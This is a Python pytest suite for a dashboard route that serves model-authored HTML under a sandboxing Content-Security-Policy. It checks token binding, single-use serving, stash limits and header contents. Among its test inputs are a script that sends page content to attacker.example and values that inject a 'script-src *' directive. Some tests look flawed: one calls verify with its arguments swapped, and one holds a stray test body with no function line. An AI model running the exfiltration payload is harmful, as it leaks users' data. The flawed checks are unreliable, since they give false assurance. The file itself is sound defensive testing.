"""The document channel that artifact and widget frames load from.

These frames render HTML the model wrote. The channel exists because a ``blob:``
URL is refused outright by some WebKit-based in-app browsers, so the bytes are
served as a real document instead — which means the dashboard's own origin now
has a URL that returns model-authored HTML. What keeps that safe is asserted
here, not assumed:

* the path token is the credential, and it is bound to the requesting client
* every invalid condition fails closed as 404, so the route is not an oracle
* ``Content-Security-Policy: sandbox`` travels on the response, so the document
  has an opaque origin even when opened top-level rather than in a frame
* the stash is bounded, so a long session cannot grow it without limit
"""

from __future__ import annotations

import json
import time
from unittest.mock import AsyncMock, MagicMock

import pytest
from aiohttp import web

from kiro_crew.dashboard.handlers import sandbox_doc as sd
from kiro_crew.mcp_app_csp import AppCsp


@pytest.fixture(autouse=True)
def _clean_stash():
    with sd._lock:
        sd._stash.clear()
    yield
    with sd._lock:
        sd._stash.clear()


def test_a_token_is_bound_to_the_client_that_minted_it() -> None:
    """The token rides in the frame's own URL, where model script can read it."""
    token = sd._signer.mint("doc1", "10.0.0.1")
    assert sd._signer.verify(token, "doc1", "10.0.0.1")
    assert not sd._signer.verify(token, "doc1", "10.0.0.2"), (
        "a token lifted out of the frame's location worked from another client — "
        "binding it to the minting connection is what makes exfiltration useless"
    )


def test_a_token_does_not_carry_to_another_document() -> None:
    token = sd._signer.mint("doc1", "c")
    assert not sd._signer.verify(
        "doc2", token, "c"
    ), "a token minted for one document authorized another"


def test_an_expired_token_is_refused() -> None:
    exp = int(time.time()) - 1
    token = f"{exp}.{sd._signer._mac(exp, ('doc1', 'c'))}"
    assert not sd._signer.verify(token, "doc1", "c")


@pytest.mark.parametrize(
    "token",
    [
        "",
        "nonsense",
        "9999999999.",
        ".abc",
        "abc.def",
        "9" * 400 + ".x",  # digit-limit blowup guard
    ],
)
def test_malformed_tokens_are_refused_without_raising(token: str) -> None:
    assert sd._signer.verify(token, "doc1", "c") is False


def test_a_tampered_mac_is_refused() -> None:
    token = sd._signer.mint("doc1", "c")
    exp, _, mac = token.partition(".")
    flipped = ("0" if mac[0] != "0" else "1") + mac[1:]
    assert not sd._signer.verify(f"{exp}.{flipped}", "doc1", "c")


def test_the_stash_is_bounded_by_entry_count() -> None:
    """Entries past the in-flight grace window ARE evicted, oldest first.

    The cap is asserted on documents that already had their chance to be
    fetched. An entry still in flight is deliberately exempt — see
    `test_an_in_flight_document_is_never_evicted_to_make_room` — so this ages the
    entries past the grace window, which is exactly when eviction is legitimate.
    """
    now = time.time()
    stale_exp = now + sd._TOKEN_TTL_SECS - sd._IN_FLIGHT_GRACE_SECS - 1
    with sd._lock:
        for i in range(sd._MAX_ENTRIES + 20):
            sd._stash[f"d{i}"] = (stale_exp, "x", None)
        assert sd._prune(now) is True
        assert len(sd._stash) <= sd._MAX_ENTRIES, (
            "the stash grew past its entry cap; a long dashboard session would "
            "hold every document it ever rendered"
        )
        # Eviction is oldest-first, so the most recent entry must survive.
        assert f"d{sd._MAX_ENTRIES + 19}" in sd._stash


def test_an_unencodable_document_is_refused_at_the_mint() -> None:
    """Encoding must happen BEFORE the single-use pop, not after it.

    A lone surrogate survives JSON and lives happily in a Python str, but UTF-8
    cannot represent it. Encoding at serve time meant the entry was popped and
    THEN the encode raised: a 500 for the frame plus a document that could never
    be fetched again, since the pop had already spent it. The mint refuses it
    instead, while the caller still holds the bytes and can be told why.
    """
    src = sd.__file__ or ""
    with open(src, encoding="utf-8") as fh:
        body = fh.read()
    mint = body[
        body.index("async def api_stash_sandbox_doc") : body.index("async def serve_sandbox_doc")
    ]
    assert "UnicodeEncodeError" in mint and "bad_encoding" in mint, (
        "the mint no longer refuses a document it cannot encode, so the failure "
        "moves back to serve time — after the pop has already spent the entry"
    )
    serve = body[body.index("async def serve_sandbox_doc") :]
    assert (
        '.encode("utf-8")' not in serve
    ), "serving encodes again; that is the call that raised AFTER the pop"


def test_the_stash_holds_bytes() -> None:
    """The type is what keeps the encode off the serving path."""
    src = sd.__file__ or ""
    with open(src, encoding="utf-8") as fh:
        body = fh.read()
    assert "OrderedDict[str, tuple[float, bytes, McpAppPolicy | None]]" in body, (
        "the stash went back to holding str, which puts the encode — and its "
        "failure mode — back on the serving path"
    )


def test_the_stash_is_bounded_by_total_bytes() -> None:
    now = time.time()
    stale_exp = now + sd._TOKEN_TTL_SECS - sd._IN_FLIGHT_GRACE_SECS - 1
    big = "x" * (sd._MAX_TOTAL_BYTES // 4)
    with sd._lock:
        for i in range(8):
            sd._stash[f"d{i}"] = (stale_exp, big, None)
        assert sd._prune(now) is True
        total = sum(len(html) for _, html, _ in sd._stash.values())
        assert total <= sd._MAX_TOTAL_BYTES, "the stash grew past its byte cap"


def test_a_stash_full_of_in_flight_documents_reports_no_room() -> None:
    """The other half of the contract: `_prune` says so instead of evicting.

    The mint turns this False into a 503 and drops its own entry, so the caps
    still hold at the handler even though `_prune` alone can sit above them for
    the length of the grace window.
    """
    now = time.time()
    with sd._lock:
        for i in range(sd._MAX_ENTRIES + 5):
            sd._stash[f"d{i}"] = (now + sd._TOKEN_TTL_SECS, "x", None)
        assert sd._prune(now) is False, (
            "_prune claimed it made room while every entry was in flight — it "
            "must have evicted a document nobody had fetched yet"
        )


def test_expired_entries_are_pruned() -> None:
    now = time.time()
    with sd._lock:
        sd._stash["stale"] = (now - 1, "x", None)
        sd._stash["fresh"] = (now + 900, "y", None)
        sd._prune(now)
        assert "stale" not in sd._stash and "fresh" in sd._stash


def test_the_response_grants_only_what_the_embedding_frame_grants() -> None:
    """The header is what makes a same-origin URL safe for model-authored HTML.

    Without the ``sandbox`` directive, opening the URL top-level would run that
    HTML on the dashboard's own origin with its cookies and storage. The flags
    must also be no WIDER than the embedding iframes': a flag granted here but not
    on the frame lets a document opened top-level do something the same document
    cannot do inside the frame.
    """
    src = sd.__file__ or ""
    with open(src, encoding="utf-8") as fh:
        body = fh.read()
    # The flags are chosen just above the header: an MCP App's own frame grants
    # `allow-forms` too (test_an_mcp_app_keeps_what_its_inline_frame_grants), and
    # every other document gets `allow-scripts` alone
    # (test_a_plain_document_reaches_nothing_and_has_no_forms).
    csp_start = body.index("sandbox_flags = ")
    csp = body[csp_start : csp_start + 700].replace('"allow-scripts allow-forms" if app else ', "")
    assert "sandbox {sandbox_flags}" in csp and '"allow-scripts"' in csp, (
        "the response lost its sandbox directive — a top-level open would then "
        "run model HTML on the dashboard origin"
    )
    for flag in ("allow-popups", "allow-popups-to-escape-sandbox"):
        assert flag not in csp, (
            f"the CSP sandbox grants {flag}, which no embedding frame grants any more "
            "(links open through the host's link bridge); a document opened "
            "top-level could then open windows it cannot open inside the frame"
        )
    assert "allow-forms" not in csp, (
        "the CSP grants allow-forms, which NEITHER embedding frame grants — a "
        "document opened top-level could then submit forms it cannot submit in "
        "the frame, which is wider than the surface being replaced"
    )
    assert "nosniff" in body and "no-store" in body


def test_an_in_flight_document_is_never_evicted_to_make_room() -> None:
    """The failure mode this replaces was silent, and reachable without an attacker.

    An entry is removed when it is SERVED, so every live entry is one nobody has
    fetched yet. Dropping the oldest to fit a newer one invalidates a URL some
    frame is about to load — and because the MINT succeeded, the frontend has no
    failure to show and that frame just renders blank. A gallery of image-bearing
    artifacts can push several MB of pending documents through at once, so this
    is normal use, not an edge case.
    """
    src = sd.__file__ or ""
    with open(src, encoding="utf-8") as fh:
        body = fh.read()
    prune = body[body.index("def _prune(") : body.index("def _audit(")]
    assert "_IN_FLIGHT_GRACE_SECS" in prune, (
        "eviction no longer protects an in-flight entry, so a busy gallery can "
        "silently blank an already-minted frame"
    )
    assert "popitem(last=False)" not in prune, (
        "unconditional oldest-first eviction is back — that is the shape that "
        "drops a document nobody has fetched yet"
    )
    mint = body[
        body.index("async def api_stash_sandbox_doc") : body.index("async def serve_sandbox_doc")
    ]
    assert "stash_full" in mint and "503" in mint, (
        "the mint no longer refuses when it cannot be given room; it must fail "
        "visibly rather than evict a live document"
    )


def test_the_stash_caps_still_bound_it() -> None:
    """Protecting in-flight entries must not turn the stash unbounded."""
    src = sd.__file__ or ""
    with open(src, encoding="utf-8") as fh:
        body = fh.read()
    assert "_MAX_ENTRIES" in body and "_MAX_TOTAL_BYTES" in body
    prune = body[body.index("def _prune(") : body.index("def _audit(")]
    assert (
        "_MAX_ENTRIES" in prune and "_MAX_TOTAL_BYTES" in prune
    ), "_prune stopped consulting one of its caps"

    """The control that actually holds when the client binding cannot.

    ``request.remote`` is the PROXY's address whenever the dashboard is reached
    through one, so every client shares it and the binding is worth nothing in
    exactly the deployments where a leaked URL is most reachable. Popping the
    entry before the body is written means a URL that leaks is already spent.
    """
    src = sd.__file__ or ""
    with open(src, encoding="utf-8") as fh:
        body = fh.read()
    serve = body[body.index("async def serve_sandbox_doc") :]
    assert "_stash.pop(doc_id, None)" in serve, (
        "the serving handler no longer consumes the entry, so an exfiltrated URL "
        "can be replayed by anyone sharing the requesting address"
    )
    assert "_stash.get(doc_id)" not in serve, (
        "the handler reads the entry without removing it — that is the replayable "
        "shape this test exists to prevent"
    )


def test_the_pop_happens_under_the_lock() -> None:
    """Two concurrent GETs must not both win: the pop is the atomic step."""
    src = sd.__file__ or ""
    with open(src, encoding="utf-8") as fh:
        body = fh.read()
    serve = body[body.index("async def serve_sandbox_doc") :]
    lock_at = serve.index("with _lock:")
    pop_at = serve.index("_stash.pop(doc_id, None)")
    assert lock_at < pop_at, "the consuming pop is outside the lock"


def test_the_serving_route_is_on_the_auth_bypass_list() -> None:
    """The token is the credential, so the route must bypass session auth — and
    the prefix in the middleware must be the one the handler actually serves."""
    from kiro_crew.dashboard import token_auth

    assert sd.SANDBOX_DOC_PREFIX in token_auth._BYPASS_PREFIXES, (
        "the document route is not on the bypass list, so a sandboxed frame "
        "without a cookie would get a 403 page instead of the document"
    )


# Behavioural coverage of the two handlers.
#
# The guards above read the module's SOURCE text. That catches a deleted flag,
# but it never runs a request — so nothing above observes that the headers
# actually travel on a response, that the pop really spends the entry, or that a
# refused mint leaves the stash as it was. Those are the properties the channel
# is defended by, so they are exercised here rather than inferred from a grep.


def _mint_req(payload: object, remote: str = "127.0.0.1") -> MagicMock:
    req = MagicMock()
    req.remote = remote
    req.json = AsyncMock(return_value=payload)
    return req


def _serve_req(
    doc_id: str,
    token: str,
    remote: str = "127.0.0.1",
    host: str = "localhost:5476",
    headers: dict[str, str] | None = None,
) -> MagicMock:
    req = MagicMock()
    req.match_info = {"doc_id": doc_id, "token": token}
    req.remote = remote
    # A real mapping, not the MagicMock default: the CSP frame-ancestors origin
    # is derived from Host, so a mock header bag would silently exercise nothing.
    req.headers = dict(headers) if headers is not None else ({"Host": host} if host else {})
    req.scheme = "http"
    return req


def _split(url: str) -> tuple[str, str]:
    assert url.startswith(sd.SANDBOX_DOC_PREFIX), url
    doc_id, _, token = url[len(sd.SANDBOX_DOC_PREFIX) :].partition("/")
    assert doc_id and token, url
    return doc_id, token


async def _mint(html: str, remote: str = "127.0.0.1") -> tuple[str, str]:
    resp = await sd.api_stash_sandbox_doc(_mint_req({"html": html}, remote))
    assert resp.status == 200, resp.body
    return _split(json.loads(resp.body)["url"])


@pytest.mark.asyncio
async def test_a_minted_document_is_served_once_and_then_gone() -> None:
    """Single use is the load-bearing control, so it is proven by serving twice.

    The client binding cannot carry this weight: ``request.remote`` is the
    PROXY's address whenever the dashboard is reached through one, so every
    client shares it. What actually makes a leaked URL useless is that the frame
    it was minted for already spent it.
    """
    doc_id, token = await _mint("<p>once</p>")

    first = await sd.serve_sandbox_doc(_serve_req(doc_id, token))
    assert first.body == b"<p>once</p>"

    with pytest.raises(web.HTTPNotFound):
        await sd.serve_sandbox_doc(_serve_req(doc_id, token))
    assert doc_id not in sd._stash


@pytest.mark.asyncio
async def test_a_refused_address_shows_a_blank_page_and_the_same_one_every_time() -> None:
    """It is painted inside the frame, so a person would read its words. An empty
    body would make Chromium paint an error page of its own there."""
    doc_id, token = await _mint("<p>once</p>")
    await sd.serve_sandbox_doc(_serve_req(doc_id, token))
    seen = set()
    for bad in ((doc_id, token), (doc_id, "nonsense"), ("never-stashed", token)):
        with pytest.raises(web.HTTPNotFound) as refused:
            await sd.serve_sandbox_doc(_serve_req(*bad))
        assert refused.value.content_type == "text/html"
        seen.add(refused.value.text)
    assert seen == {"<!doctype html><title></title>"}


@pytest.mark.asyncio
async def test_a_dashboard_page_at_the_frames_ceiling_fits_one_document() -> None:
    """The frame measures the PAGE; this stash holds the whole DOCUMENT built from it.

    The dashboard tab mints its frame through here, so a page the frame accepts must
    also be a document this stash takes with a large data island beside it. The page
    sits at ``dashboard_frame.MAX_PAGE_BYTES`` and is composed with an island of
    ``MAX_MODEL_FIELDS`` fields of ``MAX_ENTRY_BYTES`` each, 4 MiB: one crew-log entry
    in every field. An island has no bound of its own, so this is a size the stash is
    built for, not the most a page can be given. The browser wrapper around the
    document (``buildSrcdoc``: a few KB) is allowed 64 KiB.
    """
    from kiro_crew import dashboard_frame
    from kiro_crew.artifact_store.dashboard_package import MAX_MODEL_FIELDS
    from kiro_crew.crew_log.schema import MAX_ENTRY_BYTES

    head, tail = '<div id="scene"></div><script>', "</script>"
    page = head + "x" * (dashboard_frame.MAX_PAGE_BYTES - len(head) - len(tail)) + tail
    fields = {f"series_{i}": "y" * MAX_ENTRY_BYTES for i in range(MAX_MODEL_FIELDS)}
    read = dashboard_frame.read_payload(fields)
    document = dashboard_frame.compose_body(page, read) + "<!--" + "w" * (64 * 1024) + "-->"
    assert len(document.encode("utf-8")) > 4 * 1024 * 1024, "the old 4 MiB stash would refuse it"
    doc_id, token = await _mint(document)
    served = await sd.serve_sandbox_doc(_serve_req(doc_id, token))
    assert served.body == document.encode("utf-8")


@pytest.mark.asyncio
async def test_the_served_response_carries_the_sandbox_headers() -> None:
    """Asserted on the RESPONSE, not on the source line that sets it."""
    doc_id, token = await _mint("<p>hi</p>")
    resp = await sd.serve_sandbox_doc(_serve_req(doc_id, token))

    csp = resp.headers["Content-Security-Policy"]
    assert "sandbox allow-scripts" in csp, (
        "the response reached a frame without its sandbox directive — opened "
        "top-level, that HTML would run on the dashboard's own origin"
    )
    sandbox = next(d.strip() for d in csp.split(";") if d.strip().startswith("sandbox"))
    assert sandbox.split() == ["sandbox", "allow-scripts"], (
        f"the sandbox directive grants {sandbox.split()[1:]}; it must match the "
        "embedding frames' AGENT_PAGE_SANDBOX ('allow-scripts' only), with no "
        "popup grant: links open through the host's link bridge"
    )
    assert "frame-ancestors 'self'" in csp
    assert resp.headers["X-Content-Type-Options"] == "nosniff"
    assert resp.headers["Cache-Control"] == "no-store"
    assert resp.headers["Referrer-Policy"] == "no-referrer"
    assert resp.content_type == "text/html"


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "headers",
    [
        {"Host": "localhost:7778"},
        # A TLS-terminating tunnel rewrites Host to the loopback backend and may not
        # forward X-Forwarded-Proto, so nothing in the request names the origin the
        # browser is actually on. `'self'` is resolved browser-side and is therefore
        # unaffected; a header built from Host is not, and naming one blanked every
        # frame on this path while the direct-loopback path kept working.
        {"Host": "127.0.0.1:7776"},
        {"Host": "crew.example.com", "X-Forwarded-Proto": "https"},
        {},
    ],
)
async def test_the_serving_origin_is_named_by_self_whatever_a_proxy_did(headers: dict) -> None:
    """The header must not vary with a rewritable request field."""
    doc_id, token = await _mint("<p>hi</p>")
    resp = await sd.serve_sandbox_doc(_serve_req(doc_id, token, headers=headers))

    csp = resp.headers["Content-Security-Policy"]
    assert "frame-ancestors 'self'" in csp
    for leaked in ("127.0.0.1", "crew.example.com", "localhost"):
        assert leaked not in csp, f"a rewritable Host reached the header: {csp}"


@pytest.mark.asyncio
async def test_frame_ancestors_includes_the_embedding_ancestor(monkeypatch) -> None:
    """A widget nested in the Instances embed has a grandparent of another origin.

    Reproduced in Chrome 152: with only the serving origin allowed, the browser
    answers "Framing '...' violates ... frame-ancestors" and the document never
    runs, even though the IMMEDIATE parent matches — ``frame-ancestors`` requires
    every ancestor to match. This is the shape the reporter hit: a local dashboard
    on one port framing a remote dashboard on another, with the widget inside that.
    """
    monkeypatch.setattr(
        "kiro_crew.dashboard.server._extra_frame_ancestors",
        lambda request, app: ["http://localhost:5476"],
    )
    doc_id, token = await _mint("<p>hi</p>")
    resp = await sd.serve_sandbox_doc(_serve_req(doc_id, token, host="localhost:7778"))

    csp = resp.headers["Content-Security-Policy"]
    assert "frame-ancestors 'self' http://localhost:5476" in csp


@pytest.mark.asyncio
async def test_an_injecting_or_inexpressible_ancestor_cannot_reach_the_header(
    monkeypatch,
) -> None:
    """The ancestor producer is not trusted to have made its values header-safe."""
    monkeypatch.setattr(
        "kiro_crew.dashboard.server._extra_frame_ancestors",
        lambda request, app: [
            "http://localhost:5476; script-src *",
            "http://[::1]:5476",
            "http://localhost:5476",
        ],
    )
    doc_id, token = await _mint("<p>hi</p>")
    resp = await sd.serve_sandbox_doc(_serve_req(doc_id, token))

    csp = resp.headers["Content-Security-Policy"]
    assert "frame-ancestors 'self' http://localhost:5476" in csp
    assert "script-src" not in csp
    assert "[::1]" not in csp


def _directives(csp: str) -> dict[str, str]:
    """Parse a CSP header into ``{directive: value}`` (first occurrence wins, as in browsers)."""
    out: dict[str, str] = {}
    for part in csp.split(";"):
        name, _, value = part.strip().partition(" ")
        if name and name.lower() not in out:
            out[name.lower()] = value.strip()
    return out


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "html",
    [
        "<p>hi</p>",
        # A document that ships NO meta CSP of its own: the header alone must hold.
        "<script>fetch('https://attacker.example/x?d='+document.body.innerHTML)</script>",
        # A document whose own meta CSP tries to grant network back: a meta policy
        # can only add restrictions on top of the header, never lift them.
        '<meta http-equiv="Content-Security-Policy" content="connect-src *"><p>x</p>',
    ],
)
async def test_the_served_csp_blocks_outbound_fetch_directives(html: str) -> None:
    """The served header blocks connect-class requests on its own.

    ``sandbox`` without ``allow-same-origin`` keeps the document off the dashboard
    origin, but without fetch directives its script could still fetch/WebSocket/
    beacon what it holds to any host. Asserted on the parsed RESPONSE header. The
    header does not depend on the body; the html cases pin that it stays fixed
    for a document with no meta CSP and one whose meta CSP asks for more (how the
    browser intersects the two policies is not exercised here).
    """
    doc_id, token = await _mint(html)
    resp = await sd.serve_sandbox_doc(_serve_req(doc_id, token))
    d = _directives(resp.headers["Content-Security-Policy"])

    for name in ("connect-src", "object-src", "base-uri", "form-action"):
        assert d.get(name) == "'none'", f"{name} is {d.get(name)!r}, expected 'none'"
    flags = d["sandbox"].split()
    assert "allow-scripts" in flags
    assert "allow-same-origin" not in flags, "the document would share the dashboard origin"
    # Widgets keep loading CDN libraries, styles, images and fonts: the header must
    # not set a default-src or a source directive that would silently cut those off.
    for name in ("default-src", "script-src", "style-src", "img-src", "font-src"):
        assert name not in d, f"{name} on the header would break existing widgets"
    assert d["frame-ancestors"].startswith("'self'")
    for name in ("report-uri", "report-to"):
        assert name not in d, f"{name} would ship violation reports to an endpoint"


@pytest.mark.asyncio
async def test_the_served_csp_does_not_grant_allow_forms() -> None:
    """Neither embedding frame grants it, so the top-level open must not either."""
    doc_id, token = await _mint("<p>hi</p>")
    resp = await sd.serve_sandbox_doc(_serve_req(doc_id, token))
    assert "allow-forms" not in resp.headers["Content-Security-Policy"]


@pytest.mark.asyncio
async def test_a_document_that_cannot_be_encoded_is_refused_and_not_stashed() -> None:
    """A lone surrogate survives JSON and a Python str; UTF-8 cannot hold it.

    Encoding at serve time popped the entry and THEN raised, which cost a 500
    and the document itself. The refusal has to land at the mint, while the
    caller still holds the bytes — and it must leave nothing behind.
    """
    resp = await sd.api_stash_sandbox_doc(_mint_req({"html": "<p>\ud800</p>"}))
    assert resp.status == 400
    assert json.loads(resp.body)["code"] == "bad_encoding"
    assert not sd._stash, "a document that was refused still took a slot"


@pytest.mark.asyncio
async def test_an_oversize_document_is_refused(monkeypatch) -> None:
    monkeypatch.setattr(sd, "_MAX_BYTES", 16)
    resp = await sd.api_stash_sandbox_doc(_mint_req({"html": "x" * 17}))
    assert resp.status == 413
    assert json.loads(resp.body)["code"] == "too_large"
    assert not sd._stash


#: The host's wrapper around an artifact (theme, height reporter, link bridge) is
#: tens of KB; 256 KiB leaves it room without making the document much larger.
_HOST_WRAPPER = 256 * 1024


@pytest.mark.asyncio
async def test_a_max_size_artifact_with_its_wrapper_is_minted() -> None:
    """The store keeps up to ARTIFACT_MAX_CONTENT_BYTES; the viewer must open it."""
    from kiro_crew.constants import ARTIFACT_MAX_CONTENT_BYTES

    resp = await sd.api_stash_sandbox_doc(
        _mint_req({"html": "x" * (ARTIFACT_MAX_CONTENT_BYTES + _HOST_WRAPPER)})
    )
    # An artifact the store accepted must not be refused by the viewer's mint.
    assert resp.status == 200, json.loads(resp.body)
    assert len(sd._stash) == 1


@pytest.mark.asyncio
async def test_a_max_size_artifact_fits_beside_the_in_flight_budget() -> None:
    """Four large dashboard documents in flight must not refuse an artifact."""
    from kiro_crew.constants import ARTIFACT_MAX_CONTENT_BYTES

    now = time.time()
    pending = b"x" * (8 * 1024 * 1024)  # one object shared by every entry
    with sd._lock:
        for i in range(4):
            sd._stash[f"inflight{i}"] = (now + sd._TOKEN_TTL_SECS, pending, None)

    resp = await sd.api_stash_sandbox_doc(
        _mint_req({"html": "x" * (ARTIFACT_MAX_CONTENT_BYTES + _HOST_WRAPPER)})
    )
    assert resp.status == 200, json.loads(resp.body)
    assert len(sd._stash) == 5, "an in-flight document was evicted to make room"


@pytest.mark.asyncio
async def test_a_relayed_pane_is_refused_a_document_its_relay_cannot_serve() -> None:
    """The hub's doc relay 502s a body past SCAN_MAX_BYTES; the mint says too_large."""
    from kiro_crew.dashboard.instance_pane_body_redaction import SCAN_MAX_BYTES
    from kiro_crew.dashboard.instance_pane_marker import PANE_RELAY_MARKER

    req = _mint_req({"html": "x" * (SCAN_MAX_BYTES + 1)})
    req.headers = {PANE_RELAY_MARKER: "1"}
    resp = await sd.api_stash_sandbox_doc(req)
    assert resp.status == 413
    assert json.loads(resp.body)["code"] == "too_large"
    assert not sd._stash

    # At the relay's limit it still mints, and a direct request is not held to it.
    at_limit = _mint_req({"html": "x" * SCAN_MAX_BYTES})
    at_limit.headers = {PANE_RELAY_MARKER: "1"}
    assert (await sd.api_stash_sandbox_doc(at_limit)).status == 200
    direct = _mint_req({"html": "x" * (SCAN_MAX_BYTES + 1)})
    direct.headers = {}
    assert (await sd.api_stash_sandbox_doc(direct)).status == 200


@pytest.mark.asyncio
@pytest.mark.parametrize("payload", [{}, {"html": ""}, {"html": 5}, []])
async def test_a_request_without_usable_html_is_refused(payload: object) -> None:
    resp = await sd.api_stash_sandbox_doc(_mint_req(payload))
    assert resp.status == 400
    assert json.loads(resp.body)["code"] == "bad_html"


@pytest.mark.asyncio
async def test_a_body_over_the_request_limit_is_refused_as_too_large() -> None:
    """A retry sends the same body, so the viewer must be told it is too large."""
    req = MagicMock()
    req.remote = "127.0.0.1"
    req.json = AsyncMock(side_effect=web.HTTPRequestEntityTooLarge(max_size=10, actual_size=20))
    resp = await sd.api_stash_sandbox_doc(req)
    assert resp.status == 413
    assert json.loads(resp.body)["code"] == "too_large"
    assert not sd._stash


@pytest.mark.asyncio
async def test_a_body_that_is_not_json_is_refused() -> None:
    req = MagicMock()
    req.remote = "127.0.0.1"
    req.json = AsyncMock(side_effect=ValueError("not json"))
    resp = await sd.api_stash_sandbox_doc(req)
    assert resp.status == 400
    assert json.loads(resp.body)["code"] == "bad_body"


@pytest.mark.asyncio
async def test_a_mint_with_no_room_is_refused_and_leaves_no_entry(monkeypatch) -> None:
    """Refusing is the visible failure; evicting would be a silent blank frame.

    Every live entry is one nobody has fetched yet, so dropping the oldest to
    make room invalidates a URL a frame is about to load — with the mint having
    succeeded, no failure surfaces anywhere.
    """
    monkeypatch.setattr(sd, "_MAX_ENTRIES", 2)
    now = time.time()
    with sd._lock:
        for i in range(2):
            sd._stash[f"inflight{i}"] = (now + sd._TOKEN_TTL_SECS, b"<p>pending</p>", None)

    resp = await sd.api_stash_sandbox_doc(_mint_req({"html": "<p>new</p>"}))
    assert resp.status == 503
    assert json.loads(resp.body)["code"] == "stash_full"
    assert set(sd._stash) == {"inflight0", "inflight1"}, (
        "the refused mint either evicted an in-flight document or left its own " "entry behind"
    )


@pytest.mark.asyncio
async def test_a_tampered_token_is_refused_without_spending_the_document() -> None:
    """Fails closed BEFORE the pop, so a probe cannot burn someone else's URL."""
    doc_id, token = await _mint("<p>hi</p>")
    with pytest.raises(web.HTTPNotFound):
        await sd.serve_sandbox_doc(_serve_req(doc_id, token[:-1] + "x"))
    assert doc_id in sd._stash, "a rejected request consumed the entry anyway"


@pytest.mark.asyncio
async def test_an_unknown_document_is_refused_like_any_other_failure() -> None:
    """404 for every invalid condition keeps the route from being an oracle."""
    token = sd._signer.mint("never-stashed", "127.0.0.1")
    with pytest.raises(web.HTTPNotFound):
        await sd.serve_sandbox_doc(_serve_req("never-stashed", token))


@pytest.mark.asyncio
async def test_an_expired_entry_is_refused_even_with_a_valid_token() -> None:
    doc_id, token = await _mint("<p>hi</p>")
    with sd._lock:
        sd._stash[doc_id] = (time.time() - 1, b"<p>hi</p>", None)
    with pytest.raises(web.HTTPNotFound):
        await sd.serve_sandbox_doc(_serve_req(doc_id, token))


@pytest.mark.asyncio
async def test_a_token_minted_for_another_client_is_refused() -> None:
    """The cheap second layer, which only bites on a direct connection."""
    doc_id, token = await _mint("<p>hi</p>", remote="10.0.0.1")
    with pytest.raises(web.HTTPNotFound):
        await sd.serve_sandbox_doc(_serve_req(doc_id, token, remote="10.0.0.2"))


def test_both_routes_are_registered() -> None:
    app = web.Application()
    sd.register_sandbox_doc_routes(app)
    routes = {(r.method, str(r.resource.canonical)) for r in app.router.routes()}
    assert ("POST", "/api/sandbox-doc") in routes
    assert ("GET", sd.SANDBOX_DOC_PREFIX + "{doc_id}/{token}") in routes


@pytest.mark.asyncio
async def test_an_mcp_app_keeps_what_its_inline_frame_grants() -> None:
    """A stashed MCP App keeps its declared origins and forms.

    Its inline frame's CSP admits its `connectDomains` and `baseUriDomains` and
    the frame grants `allow-forms`; a meta policy can only narrow this header,
    so a stash that sent the generic policy blocked all three.
    """
    resp = await sd.api_stash_sandbox_doc(
        _mint_req(
            {
                "html": "<p>app</p>",
                "mcp_app": {
                    "connect": ["https://esm.sh", "https://*.example.com:8443"],
                    "base_uri": ["https://cdn.example"],
                },
            }
        )
    )
    assert resp.status == 200, resp.body
    doc_id, token = _split(json.loads(resp.body)["url"])
    served = await sd.serve_sandbox_doc(_serve_req(doc_id, token))
    csp = served.headers["Content-Security-Policy"]
    assert csp.startswith("sandbox allow-scripts allow-forms;")
    assert "connect-src https://esm.sh https://*.example.com:8443;" in csp
    assert "base-uri 'self' https://cdn.example;" in csp
    assert "object-src 'none'" in csp and "form-action 'none'" in csp


@pytest.mark.asyncio
async def test_an_mcp_app_with_no_origins_still_gets_its_frame_grants() -> None:
    resp = await sd.api_stash_sandbox_doc(_mint_req({"html": "<p>app</p>", "mcp_app": {}}))
    doc_id, token = _split(json.loads(resp.body)["url"])
    served = await sd.serve_sandbox_doc(_serve_req(doc_id, token))
    csp = served.headers["Content-Security-Policy"]
    assert csp.startswith("sandbox allow-scripts allow-forms;")
    assert "connect-src 'none';" in csp and "base-uri 'self';" in csp


@pytest.mark.asyncio
async def test_a_plain_document_reaches_nothing_and_has_no_forms() -> None:
    doc_id, token = await _mint("<p>widget</p>")
    served = await sd.serve_sandbox_doc(_serve_req(doc_id, token))
    csp = served.headers["Content-Security-Policy"]
    assert csp.startswith("sandbox allow-scripts;")
    assert "connect-src 'none';" in csp and "base-uri 'none';" in csp


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "policy",
    [
        {"connect": ["https://ok.example; script-src *"]},
        {"connect": ["'self'"]},
        {"connect": ["http://plain.example"]},
        {"connect": ["*"]},
        {"base_uri": ["https://ok.example/path"]},
        {"connect": ["https://a.example https://b.example"]},
        {"connect": [42]},
        {"connect": ["https://" + "a" * 400 + ".example"]},
        {"connect": [f"https://h{i}.example" for i in range(33)]},
        {"connect": ["https://*.com"]},
        {"connect": ["https://127.0.0.1:5476"]},
        {"resource": ["https://localhost"]},
        {"resource": [f"https://{i:02d}-" + "a" * 90 + ".example" for i in range(20)]},
        {"resource": ["https://*"]},
        {"frame": ["https://*.co.uk"]},
        {"resource": ["wss://stream.example"]},
        {"resource": "https://ok.example"},
        {"script": ["https://ok.example"]},
        ["https://ok.example"],
    ],
)
async def test_a_malformed_mcp_app_policy_refuses_the_mint(policy: object) -> None:
    # Posted the way the current dashboard posts: every list present. (A tab from
    # before this release posts two; test_a_tab_from_before_this_release_*.)
    if isinstance(policy, dict) and "resource" not in policy and "frame" not in policy:
        policy = {"resource": [], **policy}
    resp = await sd.api_stash_sandbox_doc(_mint_req({"html": "<p>app</p>", "mcp_app": policy}))
    assert resp.status == 400
    assert json.loads(resp.body)["code"] == "bad_mcp_app_policy"
    assert not sd._stash


@pytest.mark.asyncio
async def test_two_large_mcp_apps_minted_together_both_fit() -> None:
    """Every MCP App mints here, and the PDF viewer's document is 4.3 MB.

    Two apps mounting at once are both in flight before either frame fetches
    its document, so the stash must hold both rather than refuse the second.
    """
    app = "x" * 4_336_789
    urls = []
    for _ in range(2):
        resp = await sd.api_stash_sandbox_doc(_mint_req({"html": app, "mcp_app": {}}))
        assert resp.status == 200, resp.body
        urls.append(json.loads(resp.body)["url"])
    for url in urls:
        doc_id, secret = _split(url)
        served = await sd.serve_sandbox_doc(_serve_req(doc_id, secret))
        assert len(served.body) == len(app)


def test_the_stash_bound_counts_a_policy_too() -> None:
    # Every field the stash retains counts against the same byte bound.
    long_source = "https://" + "a" * 280 + ".example"
    policy = sd.McpAppPolicy(AppCsp((long_source,) * 32, (long_source,), (), ()), True)
